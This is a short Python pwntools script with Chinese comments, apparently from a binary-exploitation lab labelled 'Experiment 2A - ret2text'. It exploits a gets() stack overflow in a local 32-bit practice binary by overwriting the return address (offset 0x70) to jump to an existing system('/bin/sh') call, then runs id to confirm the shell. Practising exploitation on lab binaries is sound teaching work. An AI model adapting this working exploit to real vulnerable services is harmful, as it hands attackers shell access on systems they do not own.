#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A - ret2text
目标程序：ret2text (32位, 仅开启 NX, No PIE)
漏洞：main() 中 gets() 造成栈溢出
利用：程序内已存在调用 system("/bin/sh") 的代码片段，
      覆盖 main 的返回地址为该片段入口即可劫持控制流。
偏移：gdb + cyclic 测得 ebp - s = 0x6c，加上保存的 ebp(4)，
      到返回地址的覆盖长度为 0x70。
目标地址 0x0804863a：
    movl $0x8048763, (%esp)   ; 0x8048763 = "/bin/sh"
    call system@plt
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')
elf = ELF('./ret2text')

offset   = 0x70           # gdb + cyclic 实测：buf 到返回地址 0x70 字节（含保存的 ebp）
target   = 0x0804863a     # secure() 中调用 system("/bin/sh") 的入口

io = process('./ret2text')
io.recvuntil(b'?')        # "There is something amazing here, do you know anything?"

payload  = b'A' * offset
payload += p32(target)
io.sendline(payload)

# 拿到 shell 后执行命令以验证
io.sendline(b'id')
io.sendline(b'echo ===PWNED_ret2text===')
io.sendline(b'exit')
print(io.recvall(timeout=8).decode(errors='ignore'))
